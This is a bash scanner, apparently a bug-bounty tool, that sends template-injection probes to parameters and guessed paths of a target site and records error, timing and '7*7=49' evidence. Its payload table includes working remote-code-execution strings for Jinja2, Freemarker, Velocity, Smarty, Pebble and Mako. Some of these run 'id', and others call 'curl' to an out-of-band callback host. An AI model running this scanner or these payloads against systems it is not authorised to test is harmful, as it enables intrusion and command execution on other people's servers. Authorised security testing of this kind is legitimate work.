#!/usr/bin/env bash
set -euo pipefail

usage() {
  echo "Usage: $0 <target> <output_dir>"
  echo "  target     - URL or domain to test for blind SSTI"
  echo "  output_dir - Directory for output files"
  echo ""
  echo "Environment variables:"
  echo "  BB_XSS_CALLBACK - OOB callback URL (e.g., interactsh URL)"
  echo ""
  echo "Exit codes:"
  echo "  0 - Success"
  echo "  1 - General error"
  echo "  3 - Rate limited"
  echo "  4 - Tool crash"
  echo "  5 - Fatal error"
  exit 1
}

[ $# -lt 2 ] && usage

TARGET="$1"
OUTPUT_DIR="$2"

mkdir -p "$OUTPUT_DIR"

for tool in curl jq; do
  if ! command -v "$tool" &>/dev/null; then
    echo "[ERROR] Required tool not found: $tool" >&2
    exit 5
  fi
done

if [[ "$TARGET" != http* ]]; then
  TARGET="https://$TARGET"
fi

TIMESTAMP=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
FINDINGS=()

CALLBACK_URL="${BB_XSS_CALLBACK:-https://blind-ssti-placeholder.example.com/bb-hunter}"
if echo "$CALLBACK_URL" | grep -q "placeholder"; then
  echo "[WARN] BB_XSS_CALLBACK not set. OOB tests will use placeholder URL." >&2
fi

# Polyglot payload that triggers errors in multiple template engines
POLYGLOT='${{<%[%'"'"'"}}\%'

# Engine-specific payloads
declare -A ENGINE_PAYLOADS=(
  # Jinja2 / Python
  ["jinja2_math"]='{{7*7}}'
  ["jinja2_math2"]='{{7*'"'"'7'"'"'}}'
  ["jinja2_config"]='{{config}}'
  ["jinja2_timeout"]='{% for i in range(9999999) %}{% endfor %}'
  ["jinja2_error"]='{{1/0}}'
  ["jinja2_oob"]='{{config.__class__.__init__.__globals__['"'"'os'"'"'].popen('"'"'curl '"'"'+CALLBACK).read()}}'

  # Twig / PHP
  ["twig_math"]='{{7*7}}'
  ["twig_version"]='{{_self.env.getExtension('"'"'Twig_Extension_Debug'"'"')}}'
  ["twig_error"]='{{1/0}}'

  # Freemarker / Java
  ["freemarker_math"]='${7*7}'
  ["freemarker_seq"]='<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}'
  ["freemarker_oob"]='${product.getClass().forName("java.lang.Runtime").getMethod("exec","".class).invoke(product.getClass().forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"curl+CALLBACK")}'

  # Velocity / Java
  ["velocity_math"]='${7*7}'
  ["velocity_code"]='#set($s="") #set($str=$s.class.forName("java.lang.Runtime")) #set($m=$str.getMethod("exec","".class)) #set($exec=$m.invoke($str.getMethod("getRuntime").invoke(null),"id"))'

  # Smarty / PHP
  ["smarty_math"]='{$smarty.version}'
  ["smarty_code"]='{php}echo `id`;{/php}'
  ["smarty_error"]='{7/0}'

  # Pebble / Java
  ["pebble_math"]='{{7*7}}'
  ["pebble_rce"]='{% for i in "".class.forName("java.lang.Runtime").getMethod("exec","".class).invoke("".class.forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id").text.split("\n") %}{{i}}{% endfor %}'

  # Mako / Python
  ["mako_math"]='${7*7}'
  ["mako_rce"]='<%import os%>${os.popen("curl CALLBACK").read()}'

  # Handlebars / JS
  ["handlebars_proto"]='{{#with "__proto__"}}{{constructor}}{{/with}}'

  # Error-based universal
  ["universal_error1"]='${1/0}'
  ["universal_error2"]='<%= 1/0 %>'
  ["universal_error3"]='#{1/0}'
)

test_ssti_blind() {
  local url="$1"
  local param="$2"
  local payload="$3"
  local engine="$4"
  local test_name="$5"
  local baseline_time="$6"

  # Replace CALLBACK in payload
  local actual_payload="${payload//CALLBACK/${CALLBACK_URL}}"

  local encoded_payload
  encoded_payload=$(python3 -c "import urllib.parse; print(urllib.parse.quote('''$actual_payload'''))" 2>/dev/null || \
    echo "$actual_payload" | sed 's/{/%7B/g;s/}/%7D/g;s/ /+/g')

  local start_time end_time elapsed
  start_time=$(date +%s%N)

  local response http_code
  if echo "$url" | grep -q "?"; then
    response=$(curl -sk -m 20 -w "\n__HTTP_CODE__%{http_code}" \
      "${url}&${param}=${encoded_payload}" 2>/dev/null) || true
  else
    response=$(curl -sk -m 20 -w "\n__HTTP_CODE__%{http_code}" \
      "${url}?${param}=${encoded_payload}" 2>/dev/null) || true
  fi

  end_time=$(date +%s%N)
  elapsed=$(( (end_time - start_time) / 1000000 ))

  http_code=$(echo "$response" | grep "__HTTP_CODE__" | sed 's/__HTTP_CODE__//' || echo "000")
  local body
  body=$(echo "$response" | grep -v "__HTTP_CODE__" || true)

  local vulnerable=false
  local severity="info"
  local detail=""

  # Error-based detection
  if echo "$body" | grep -qiE "TemplateSyntaxError|UndefinedError|jinja2|freemarker|velocity|Twig|Smarty|Parse error|syntax error"; then
    local error_snippet
    error_snippet=$(echo "$body" | grep -iE "TemplateSyntaxError|UndefinedError|jinja2|freemarker|velocity|Twig|Smarty" | head -1 | cut -c1-100)
    vulnerable=true
    severity="high"
    detail="Template engine error detected: $error_snippet"
  fi

  # Timing-based detection (timeout payloads)
  if echo "$test_name" | grep -q "timeout"; then
    local time_diff=$(( elapsed - baseline_time ))
    if [ "$time_diff" -gt 3000 ]; then
      vulnerable=true
      severity="high"
      detail="Timing-based SSTI: Response took ${elapsed}ms (${time_diff}ms longer than baseline ${baseline_time}ms)"
    fi
  fi

  # Math evaluation detection (7*7=49)
  if echo "$body" | grep -qE "\b49\b"; then
    vulnerable=true
    severity="critical"
    detail="Math evaluation confirmed: 7*7=49 found in response - SSTI confirmed"
  fi

  local payload_safe
  payload_safe=$(echo "$actual_payload" | sed 's/"/\\"/g' | head -c 200)
  local url_safe
  url_safe=$(echo "$url" | sed 's/"/\\"/g')
  local detail_safe
  detail_safe=$(echo "$detail" | sed 's/"/\\"/g')

  echo "{\"url\":\"$url_safe\",\"param\":\"$param\",\"engine\":\"$engine\",\"test\":\"$test_name\",\"payload\":\"$payload_safe\",\"response_time_ms\":$elapsed,\"http_code\":\"$http_code\",\"vulnerable\":$vulnerable,\"severity\":\"$severity\",\"detail\":\"$detail_safe\"}"
}

echo "[*] Starting Blind SSTI check on $TARGET" >&2

# Build list of URLs and parameters to test
URLS=()
PARAMS=("name" "search" "q" "template" "msg" "message" "text" "content" "title" "subject" "greeting" "input" "data" "value" "page" "view" "filename")

# Find parameters from the base URL
if echo "$TARGET" | grep -q "?"; then
  BASE_URL="${TARGET%%\?*}"
  PARAM_STR="${TARGET#*\?}"
  IFS='&' read -ra EXISTING_PARAMS <<< "$PARAM_STR"
  for p in "${EXISTING_PARAMS[@]}"; do
    param_name="${p%%=*}"
    PARAMS+=("$param_name")
  done
  URLS+=("$BASE_URL")
else
  URLS+=("$TARGET")
fi

# Add common paths
for path in "/search" "/api/search" "/render" "/preview" "/template" "/email"; do
  url="${TARGET%/}${path}"
  http_code=$(curl -sk -o /dev/null -w "%{http_code}" -m 10 "$url" 2>/dev/null) || true
  [ "$http_code" != "404" ] && [ "$http_code" != "000" ] && URLS+=("$url")
done

# Get baseline response time
echo "[*] Measuring baseline response time..." >&2
BASELINE_START=$(date +%s%N)
curl -sk -m 15 -o /dev/null "${URLS[0]}" 2>/dev/null || true
BASELINE_END=$(date +%s%N)
BASELINE_TIME=$(( (BASELINE_END - BASELINE_START) / 1000000 ))
echo "[*] Baseline: ${BASELINE_TIME}ms" >&2

# Test polyglot on all params
for url in "${URLS[@]}"; do
  for param in "${PARAMS[@]}"; do
    RESULT=$(test_ssti_blind "$url" "$param" "$POLYGLOT" "polyglot" "polyglot_probe" "$BASELINE_TIME")
    FINDINGS+=("$RESULT")

    # If polyglot shows something interesting, try engine-specific payloads
    if echo "$RESULT" | jq -e '.vulnerable == true' &>/dev/null 2>&1; then
      echo "[+] Potential SSTI on $url param=$param, trying specific payloads..." >&2
      for key in "jinja2_math" "jinja2_error" "freemarker_math" "twig_math" "velocity_math"; do
        RESULT=$(test_ssti_blind "$url" "$param" "${ENGINE_PAYLOADS[$key]}" "${key%_*}" "$key" "$BASELINE_TIME")
        FINDINGS+=("$RESULT")
      done
    fi

    # Always test error-based universals
    RESULT=$(test_ssti_blind "$url" "$param" '${1/0}' "universal" "universal_div_zero" "$BASELINE_TIME")
    FINDINGS+=("$RESULT")
  done
done

# Timing test with Jinja2 loop
for url in "${URLS[@]}"; do
  RESULT=$(test_ssti_blind "$url" "q" "${ENGINE_PAYLOADS[jinja2_timeout]}" "jinja2" "jinja2_timeout" "$BASELINE_TIME")
  FINDINGS+=("$RESULT")
done

FINDINGS_JSON=$(printf '%s\n' "${FINDINGS[@]}" | jq -s '.')
VULNERABLE_COUNT=$(echo "$FINDINGS_JSON" | jq '[.[] | select(.vulnerable == true)] | length')
CRITICAL_COUNT=$(echo "$FINDINGS_JSON" | jq '[.[] | select(.severity == "critical")] | length')

cat > "$OUTPUT_DIR/blind_ssti_results.json" <<EOF
{
  "scan_type": "blind_ssti_check",
  "target": "$TARGET",
  "timestamp": "$TIMESTAMP",
  "callback_url": "$CALLBACK_URL",
  "baseline_ms": $BASELINE_TIME,
  "summary": {
    "urls_tested": ${#URLS[@]},
    "params_tested": ${#PARAMS[@]},
    "total_tests": ${#FINDINGS[@]},
    "vulnerable_count": $VULNERABLE_COUNT,
    "critical_count": $CRITICAL_COUNT
  },
  "findings": $FINDINGS_JSON
}
EOF

echo "[*] Blind SSTI check complete. Results: $OUTPUT_DIR/blind_ssti_results.json" >&2
echo "[*] Vulnerable parameters: $VULNERABLE_COUNT (Critical: $CRITICAL_COUNT)" >&2

exit 0
